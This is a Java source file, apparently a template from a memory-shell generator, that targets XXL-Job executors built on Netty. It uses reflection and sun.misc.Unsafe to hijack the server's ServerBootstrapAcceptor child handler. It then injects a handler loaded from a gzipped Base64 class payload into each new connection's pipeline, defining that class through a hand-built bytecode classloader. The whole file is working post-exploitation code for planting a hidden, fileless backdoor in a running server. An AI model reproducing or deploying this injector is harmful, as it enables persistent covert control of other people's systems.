package com.noone.javagen.injector;

import io.netty.channel.Channel;
import io.netty.channel.ChannelHandler;
import io.netty.channel.ChannelInitializer;
import io.netty.channel.ChannelPipeline;
import io.netty.channel.socket.SocketChannel;

import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.DataOutputStream;
import java.io.IOException;
import java.io.PrintStream;
import java.lang.invoke.MethodHandles;
import java.lang.reflect.Field;
import java.lang.reflect.InvocationTargetException;
import java.lang.reflect.Method;
import java.nio.channels.SelectionKey;
import java.nio.channels.Selector;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.Base64;
import java.util.List;
import java.util.UUID;
import java.util.zip.GZIPInputStream;

public class XxlJobNettyHandlerInjector extends ChannelInitializer<SocketChannel> {

    private static String msg = "";
    private static boolean ok = false;
    private static Class<?> handlerClass;
    private static ChannelHandler originalChildHandler;
    private static int loaderSequence;

    private final String handlerName = UUID.randomUUID().toString();

    public String getClassName() {
        return "{{className}}";
    }

    public String getBase64String() throws IOException {
        return "{{base64Str}}";
    }

    public XxlJobNettyHandlerInjector() {
        if (ok) {
            return;
        }
        try {
            msg = inject() ? "[*] xxl-job netty handler ready" : "[-] failed, server channel not found";
        } catch (Throwable t) {
            msg = "[-] failed " + getErrorMessage(t);
        }
        ok = true;
        System.out.println(msg);
    }

    public String toString() {
        return msg;
    }

    public boolean inject() throws Exception {
        for (Thread thread : Thread.getAllStackTraces().keySet()) {
            if (thread == null || thread.getName() == null
                    || thread.getName().indexOf("nioEventLoopGroup") < 0) {
                continue;
            }
            try {
                Object eventLoop = eventLoopOf(thread);
                if (eventLoop == null || !eventLoop.getClass().getName().endsWith("NioEventLoop")) {
                    continue;
                }
                Object selector = selectorOf(eventLoop);
                if (!(selector instanceof Selector)) {
                    continue;
                }
                for (SelectionKey key : ((Selector) selector).keys()) {
                    if (key == null) {
                        continue;
                    }
                    Channel attachedChannel = channelFromAttachment(key.attachment());
                    if (attachedChannel == null) {
                        continue;
                    }
                    ChannelPipeline pipeline = attachedChannel.pipeline();
                    if (pipeline == null) {
                        continue;
                    }
                    for (ChannelHandler candidate : pipeline.toMap().values()) {
                        if (candidate == null
                                || candidate.getClass().getName().indexOf("ServerBootstrapAcceptor") < 0) {
                            continue;
                        }
                        Field childHandler = findField(candidate.getClass(), "childHandler");
                        if (childHandler == null) {
                            continue;
                        }
                        childHandler.setAccessible(true);
                        Object original = childHandler.get(candidate);
                        if (!(original instanceof ChannelHandler)) {
                            continue;
                        }
                        originalChildHandler = (ChannelHandler) original;
                        handlerClass = loadShellClass(original);
                        setFieldValue(candidate, childHandler, this);
                        return true;
                    }
                }
            } catch (Throwable ignored) {
            }
        }
        return false;
    }

    private static Channel channelFromAttachment(Object attachment) {
        Object current = attachment;
        for (int depth = 0; depth < 4 && current != null; depth++) {
            if (current instanceof Channel) {
                return (Channel) current;
            }
            Object next = getFieldValue(current, "handle");
            if (next == null) {
                next = getFieldValue(current, "channel");
            }
            if (next == null) {
                next = getFieldValue(current, "this$0");
            }
            current = next;
        }
        return null;
    }

    private static Object eventLoopOf(Thread thread) {
        Object target = getFieldValue(thread, "target");
        Object runnable = target == null ? null : getFieldValue(target, "runnable");
        if (runnable == null) {
            runnable = target;
        }
        Object eventLoop = runnable == null ? null : getFieldValue(runnable, "val$eventExecutor");
        if (eventLoop == null && runnable != null) {
            eventLoop = getFieldValue(runnable, "this$0");
        }
        return eventLoop;
    }

    private static Object selectorOf(Object eventLoop) {
        Object selector = getFieldValue(eventLoop, "unwrappedSelector");
        if (selector != null) {
            return selector;
        }
        Object ioHandler = getFieldValue(eventLoop, "ioHandler");
        if (ioHandler != null) {
            selector = getFieldValue(ioHandler, "unwrappedSelector");
            if (selector != null) {
                return selector;
            }
            selector = getFieldValue(ioHandler, "selector");
            if (selector != null) {
                return selector;
            }
        }
        return getFieldValue(eventLoop, "selector");
    }

    private Class<?> loadShellClass(Object original) throws Exception {
        ClassLoader cl = original.getClass().getClassLoader();
        if (cl == null) {
            cl = Thread.currentThread().getContextClassLoader();
        }
        if (cl == null) {
            cl = getClass().getClassLoader();
        }
        try {
            return cl.loadClass(getClassName());
        } catch (Throwable ignored) {
        }
        byte[] raw = gzipDecompress(Base64.getDecoder().decode(getBase64String()));
        return defineInChildLoader(cl, getClassName(), raw);
    }

    protected void initChannel(SocketChannel ch) throws Exception {
        ChannelPipeline pipeline = ch.pipeline();
        if (pipeline.get(handlerName) != null) {
            return;
        }
        Class<?> shellType = handlerClass;
        if (shellType == null) {
            return;
        }
        ChannelHandler shell = (ChannelHandler) shellType.newInstance();
        if (originalChildHandler != null) {
            pipeline.addLast(originalChildHandler);
        }
        String anchor = null;
        for (String name : pipeline.names()) {
            if (name != null && name.indexOf("HttpObjectAggregator") >= 0) {
                anchor = name;
                break;
            }
        }
        if (anchor != null) {
            pipeline.addAfter(anchor, handlerName, shell);
        } else {
            pipeline.addFirst(handlerName, shell);
        }
    }

    private static synchronized Class<?> defineInChildLoader(ClassLoader target, String name, byte[] bytes) throws Exception {
        String ownerName = XxlJobNettyHandlerInjector.class.getName();
        String helperName = ownerName + "$__Loader" + (++loaderSequence);
        byte[] helperBytes = buildDefineClassHelper(helperName.replace('.', '/'));
        Class<?> helperClass = defineHelperClass(helperName, helperBytes);
        Object loader = helperClass.getConstructor(new Class[]{ClassLoader.class}).newInstance(new Object[]{target});
        return (Class<?>) helperClass.getMethod("d", new Class[]{String.class, byte[].class})
                .invoke(loader, new Object[]{name, bytes});
    }

    private static Class<?> defineHelperClass(String name, byte[] bytes) throws Exception {
        ClassLoader ownerLoader = XxlJobNettyHandlerInjector.class.getClassLoader();
        try {
            Class<?> lookupType = Class.forName("java.lang.invoke.MethodHandles$Lookup");
            Method define = lookupType.getMethod("defineClass", new Class[]{byte[].class});
            return (Class<?>) define.invoke(MethodHandles.lookup(), new Object[]{bytes});
        } catch (ClassNotFoundException ignored) {
            return defineOnJava8(ownerLoader, name, bytes);
        } catch (NoSuchMethodException ignored) {
            return defineOnJava8(ownerLoader, name, bytes);
        } catch (InvocationTargetException error) {
            Throwable cause = error.getTargetException();
            if (cause instanceof LinkageError) {
                return Class.forName(name, false, ownerLoader);
            }
            throw asException(cause);
        }
    }

    private static Class<?> defineOnJava8(ClassLoader ownerLoader, String name, byte[] bytes) throws Exception {
        String spec = System.getProperty("java.specification.version", "");
        if (!"1.8".equals(spec)) {
            throw new IllegalStateException("MethodHandles.Lookup#defineClass is unavailable on Java " + spec);
        }
        Method defineClass = ClassLoader.class.getDeclaredMethod(
                "defineClass", new Class[]{String.class, byte[].class, Integer.TYPE, Integer.TYPE});
        defineClass.setAccessible(true);
        return (Class<?>) defineClass.invoke(ownerLoader,
                new Object[]{name, bytes, Integer.valueOf(0), Integer.valueOf(bytes.length)});
    }

    private static Exception asException(Throwable error) {
        return error instanceof Exception ? (Exception) error : new RuntimeException(error);
    }

    private static byte[] buildDefineClassHelper(String internalName) throws IOException {
        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        DataOutputStream dos = new DataOutputStream(baos);
        dos.writeInt(0xCAFEBABE);
        dos.writeShort(0);
        dos.writeShort(52);

        List<byte[]> cp = new ArrayList<byte[]>();
        cp.add(null);
        int cThis = addClass(cp, internalName);
        int cSuper = addClass(cp, "java/lang/ClassLoader");
        int uInit = addUtf8(cp, "<init>");
        int uInitDesc = addUtf8(cp, "(Ljava/lang/ClassLoader;)V");
        int nSuperInit = addNameAndType(cp, uInit, uInitDesc);
        int mSuperInit = addMethodref(cp, cSuper, nSuperInit);
        int uDefine = addUtf8(cp, "d");
        int uDefineDesc = addUtf8(cp, "(Ljava/lang/String;[B)Ljava/lang/Class;");
        int uParentDefine = addUtf8(cp, "defineClass");
        int uParentDefineDesc = addUtf8(cp, "(Ljava/lang/String;[BII)Ljava/lang/Class;");
        int nParentDefine = addNameAndType(cp, uParentDefine, uParentDefineDesc);
        int mParentDefine = addMethodref(cp, cSuper, nParentDefine);
        int uCode = addUtf8(cp, "Code");

        dos.writeShort(cp.size());
        for (int i = 1; i < cp.size(); i++) {
            dos.write(cp.get(i));
        }
        dos.writeShort(0x0021);
        dos.writeShort(cThis);
        dos.writeShort(cSuper);
        dos.writeShort(0);
        dos.writeShort(0);
        dos.writeShort(2);
        writeSimpleMethod(dos, uInit, uInitDesc, uCode, 2, 2, new byte[]{
                0x2a,
                0x2b,
                (byte) 0xb7, (byte) (mSuperInit >> 8), (byte) mSuperInit,
                (byte) 0xb1
        });
        writeSimpleMethod(dos, uDefine, uDefineDesc, uCode, 5, 3, new byte[]{
                0x2a,
                0x2b,
                0x2c,
                0x03,
                0x2c,
                (byte) 0xbe,
                (byte) 0xb7, (byte) (mParentDefine >> 8), (byte) mParentDefine,
                (byte) 0xb0
        });
        dos.writeShort(0);
        dos.flush();
        return baos.toByteArray();
    }

    private static void writeSimpleMethod(DataOutputStream dos, int nameIdx, int descIdx, int codeIdx,
                                          int maxStack, int maxLocals, byte[] code) throws IOException {
        dos.writeShort(0x0001);
        dos.writeShort(nameIdx);
        dos.writeShort(descIdx);
        dos.writeShort(1);
        dos.writeShort(codeIdx);
        dos.writeInt(12 + code.length);
        dos.writeShort(maxStack);
        dos.writeShort(maxLocals);
        dos.writeInt(code.length);
        dos.write(code);
        dos.writeShort(0);
        dos.writeShort(0);
    }

    private static int addUtf8(List<byte[]> cp, String s) throws IOException {
        ByteArrayOutputStream b = new ByteArrayOutputStream();
        DataOutputStream d = new DataOutputStream(b);
        d.writeByte(1);
        byte[] utf = s.getBytes(StandardCharsets.UTF_8);
        d.writeShort(utf.length);
        d.write(utf);
        cp.add(b.toByteArray());
        return cp.size() - 1;
    }

    private static int addClass(List<byte[]> cp, String name) throws IOException {
        int u = addUtf8(cp, name);
        cp.add(new byte[]{7, (byte) (u >> 8), (byte) u});
        return cp.size() - 1;
    }

    private static int addNameAndType(List<byte[]> cp, int nameIdx, int descIdx) {
        cp.add(new byte[]{12, (byte) (nameIdx >> 8), (byte) nameIdx, (byte) (descIdx >> 8), (byte) descIdx});
        return cp.size() - 1;
    }

    private static int addMethodref(List<byte[]> cp, int clsIdx, int ntIdx) {
        cp.add(new byte[]{10, (byte) (clsIdx >> 8), (byte) clsIdx, (byte) (ntIdx >> 8), (byte) ntIdx});
        return cp.size() - 1;
    }

    private static Field findField(Class<?> cls, String name) {
        while (cls != null && cls != Object.class) {
            try {
                return cls.getDeclaredField(name);
            } catch (NoSuchFieldException ignored) {
                cls = cls.getSuperclass();
            }
        }
        return null;
    }

    private static Object getFieldValue(Object target, String name) {
        if (target == null) {
            return null;
        }
        Field field = findField(target.getClass(), name);
        if (field == null) {
            return null;
        }
        try {
            field.setAccessible(true);
            return field.get(target);
        } catch (Throwable ignored) {
            return null;
        }
    }

    private static void setFieldValue(Object target, Field field, Object value) throws Exception {
        try {
            field.setAccessible(true);
            field.set(target, value);
            return;
        } catch (Throwable ignored) {
        }
        Class<?> unsafeType = Class.forName("sun.misc.Unsafe");
        Field theUnsafe = unsafeType.getDeclaredField("theUnsafe");
        theUnsafe.setAccessible(true);
        Object unsafe = theUnsafe.get(null);
        Object base = target;
        long offset;
        if (java.lang.reflect.Modifier.isStatic(field.getModifiers())) {
            base = unsafeType.getMethod("staticFieldBase", new Class[]{Field.class}).invoke(unsafe, new Object[]{field});
            offset = ((Long) unsafeType.getMethod("staticFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{field})).longValue();
        } else {
            offset = ((Long) unsafeType.getMethod("objectFieldOffset", new Class[]{Field.class})
                    .invoke(unsafe, new Object[]{field})).longValue();
        }
        unsafeType.getMethod("putObject", new Class[]{Object.class, Long.TYPE, Object.class})
                .invoke(unsafe, new Object[]{base, Long.valueOf(offset), value});
    }

    private static byte[] gzipDecompress(byte[] data) throws IOException {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        GZIPInputStream gzip = new GZIPInputStream(new ByteArrayInputStream(data));
        try {
            byte[] buf = new byte[4096];
            int n;
            while ((n = gzip.read(buf)) >= 0) {
                out.write(buf, 0, n);
            }
        } finally {
            gzip.close();
        }
        return out.toByteArray();
    }

    private static String getErrorMessage(Throwable error) {
        ByteArrayOutputStream out = new ByteArrayOutputStream();
        PrintStream stream = new PrintStream(out);
        try {
            error.printStackTrace(stream);
            return out.toString();
        } finally {
            stream.close();
        }
    }
}
